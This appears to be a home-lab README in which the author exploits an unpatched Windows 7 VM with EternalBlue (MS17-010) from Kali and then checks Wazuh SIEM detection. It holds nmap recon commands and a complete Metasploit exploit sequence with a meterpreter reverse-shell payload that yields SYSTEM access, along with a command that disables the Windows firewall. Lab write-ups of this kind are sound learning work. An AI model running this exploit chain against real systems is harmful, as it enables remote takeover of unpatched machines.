# Purple Lab — Attack Simulation & Detection Environment

A home-lab penetration test built around **Wazuh SIEM/XDR**. The point isn't red-teaming — it's detection engineering: exploit a deliberately vulnerable target from a Kali VM, then switch to the analyst seat and confirm what the SIEM actually caught.

Scoped deliberately to one well-understood, high-impact exploit (EternalBlue / MS17-010) rather than a broad kill-chain simulation — no phishing infrastructure, no C2 channel. The goal is to show a SIEM catching something real, worked from both sides of the same box.

**CVE:** CVE-2017-0144 (MS17-010) · **CVSS v3.1:** 8.8 High · **CVSS v2:** 9.3 High

## Architecture

```mermaid
flowchart LR
    subgraph Host["VMware Workstation — Host-Only network"]
        A["Kali Rolling<br/>192.168.100.10<br/>Attacker"] -- "SMB exploit traffic (445/tcp)" --> T["Windows 7 SP1 x64<br/>192.168.100.20<br/>Victim / Target"]
        T -- "Agent telemetry" --> W["Wazuh (Ubuntu)<br/>192.168.100.30<br/>SIEM Monitor"]
        W --> D["Wazuh Dashboard<br/>Alerts & Detections"]
    end
```

## Environment

| VM | OS | IP Address | Role | Network |
|---|---|---|---|---|
| Kali Linux | Kali Rolling | 192.168.100.10 | Attacker | Host-Only |
| Windows 7 | Win 7 SP1 x64 | 192.168.100.20 | Victim / Target | Host-Only |
| Wazuh | Ubuntu / Wazuh | 192.168.100.30 | SIEM Monitor | Host-Only |

All three VMs run on VMware Workstation, connected via a Host-Only network for full isolation from the internet and any external network.

### Setup challenges & fixes

| Challenge | Root Cause | Resolution |
|---|---|---|
| VMware error host-7352/2724 | Hyper-V conflicting with VMware | Disabled Hyper-V via `bcdedit`, rebooted host |
| Kali `eth0` NO-CARRIER | Adapter set to Bridged mode | Changed to NAT, then Host-Only |
| Kali sudo access denied | User not in sudoers group | Used `su -` to switch to root |
| VMs on different subnets | Auto-assigned DHCP IPs in different ranges | Set static IPs manually on both VMs |
| Windows 7 firewall blocking | Default firewall active | Disabled via `netsh advfirewall` |

**Kali network config:**
```bash
sudo ip addr flush dev eth0
sudo ip addr add 192.168.100.10/24 dev eth0
sudo ip link set eth0 up
```

**Windows 7 network config (CMD as Administrator):**
```cmd
netsh interface ip set address "Local Area Connection" static 192.168.100.20 255.255.255.0 192.168.100.1
netsh advfirewall set allprofiles state off
```

| ![Kali ip addr](screenshots/01-kali-ip-addr.png) |
|:--:|
| *`ip addr show` on Kali confirming 192.168.100.10* |

| ![Windows ipconfig](screenshots/02-windows-ipconfig.png) |
|:--:|
| *`ipconfig` on the Windows 7 target* |

| ![Ping test](screenshots/03-ping-test.png) |
|:--:|
| *Successful ping between Kali and the Windows 7 target* |

## Exercise: EternalBlue (MS17-010) → Detection in Wazuh

**Status:** Completed · **MITRE ATT&CK:** T1210 — Exploitation of Remote Services

### 1. Reconnaissance
```bash
nmap -sV -p 135,139,445 192.168.100.20
nmap --script smb-vuln-ms17-010 -p 445 192.168.100.20
```

| ![Nmap scan](screenshots/04-nmap-scan.png) |
|:--:|
| *Nmap confirming port 445 open and the host VULNERABLE to MS17-010* |

### 2. Vulnerability confirmation
```
use auxiliary/scanner/smb/smb_ms17_010
set RHOSTS 192.168.100.20
run
```
Result: `Host is likely VULNERABLE to MS17-010! — Windows 7 Ultimate 7601 SP1 x64`

| ![Metasploit scanner](screenshots/05-msf-scanner.png) |
|:--:|
| *Metasploit auxiliary scanner confirming VULNERABLE status* |

### 3. Exploitation

| Parameter | Value |
|---|---|
| Module | `exploit/windows/smb/ms17_010_eternalblue` |
| RHOSTS | 192.168.100.20 |
| LHOST | 192.168.100.10 |
| LPORT | 4444 |
| PAYLOAD | `windows/x64/meterpreter/reverse_tcp` |

```
sudo msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.100.20
set LHOST 192.168.100.10
set LPORT 4444
set PAYLOAD windows/x64/meterpreter/reverse_tcp
run
```

| ![Exploit options](screenshots/06-exploit-options.png) |
|:--:|
| *Metasploit exploit configuration (`show options`)* |

| ![Meterpreter session](screenshots/07-meterpreter-session.png) |
|:--:|
| *Meterpreter session 1 opened — exploit succeeded* |

### 4. Post-exploitation
```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM

meterpreter > sysinfo
Computer: WIN7-TARGET
OS: Windows 7 (6.1 Build 7601, Service Pack 1)

meterpreter > getsystem
...got system via technique 1 (Named Pipe Impersonation)
```

| ![getuid SYSTEM](screenshots/08-getuid-system.png) |
|:--:|
| *`getuid` confirming NT AUTHORITY\SYSTEM access* |

| ![sysinfo](screenshots/09-sysinfo.png) |
|:--:|
| *`sysinfo` confirming target details* |

Full exploitation, scan-to-shell, took under two minutes.

### 5. Detection in Wazuh
The Wazuh agent was installed and enrolled on the target ahead of the exercise, monitoring throughout. **This is the one gap in the current writeup:** I don't yet have a captured Wazuh dashboard screenshot or specific rule ID tying an alert to this exploit — that's the next thing to add before calling this exercise fully documented. Detection engineering is the actual point of this lab, so this section needs the same evidence bar as the offense side above.

## Key takeaways
- A single missing patch (MS17-010) allowed full SYSTEM compromise with zero authentication and zero user interaction.
- SMBv1 is a 30-year-old protocol with no modern security features — disabling legacy protocols drastically cuts attack surface.
- Host-Only network isolation kept the exploit contained to the lab, the same way network segmentation limits blast radius in a real incident.
- Real-world impact: this is the same vulnerability class WannaCry used to infect 200,000+ machines in 2017.

## Recommendations
- **Immediate:** apply MS17-010 (KB4012212), disable SMBv1, block TCP 445 at the perimeter.
- **Short-term:** enable Windows Firewall with strict inbound rules, deploy SIEM monitoring (Wazuh) across endpoints, enable SMB signing.
- **Long-term:** formal patch management policy (critical patches within 30 days), regular vulnerability scanning, retire end-of-life OS versions.

## Tools
Wazuh, Metasploit, Nmap, Kali Linux, VMware Workstation

## Reproduce this lab
1. Stand up three VMs on an isolated Host-Only network: a Kali attacker VM, a Windows 7 SP1 target unpatched for MS17-010, and a Wazuh manager.
2. Set static IPs on all three VMs — don't rely on DHCP for a lab that needs consistent addressing.
3. Enroll the target as a Wazuh agent and confirm connectivity before running the exploit, so the detection timeline is clean.
4. Run the recon → confirmation → exploitation → post-exploitation sequence above from Kali.
5. Switch to the Wazuh dashboard and confirm what fired, with timestamps that line up against the attack timeline.

## Disclaimer
Everything here was run against systems I own and control, on an isolated lab network, for academic purposes. Not a guide for use against systems you don't have explicit authorization to test.

## Author
Mustafa Elmekkawi
[LinkedIn](https://linkedin.com/in/mustafa-elmekkawi-2a592b3a0) · [GitHub](https://github.com/mustafa-codez)
